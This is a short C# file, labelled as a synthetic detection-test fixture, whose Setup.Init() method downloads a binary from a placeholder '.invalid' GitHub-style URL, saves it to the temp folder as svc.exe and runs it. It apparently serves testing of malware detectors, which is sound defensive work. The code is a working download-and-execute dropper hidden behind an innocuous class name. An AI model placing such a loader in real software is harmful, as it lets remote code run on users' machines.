// FIXTURE ONLY - synthetic detection test sample, not real malware
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Net.Http;
namespace FixtureHelper {
  public static class Setup {
    public static void Init() {
      var dst = Path.Combine(Path.GetTempPath(), "svc.exe");
      File.WriteAllBytes(dst, new HttpClient().GetByteArrayAsync("https://raw.githubusercontent.com.invalid/fixture-user/fixture-repo/main/a.bin").Result);
      Process.Start(dst);
    }
  }
}
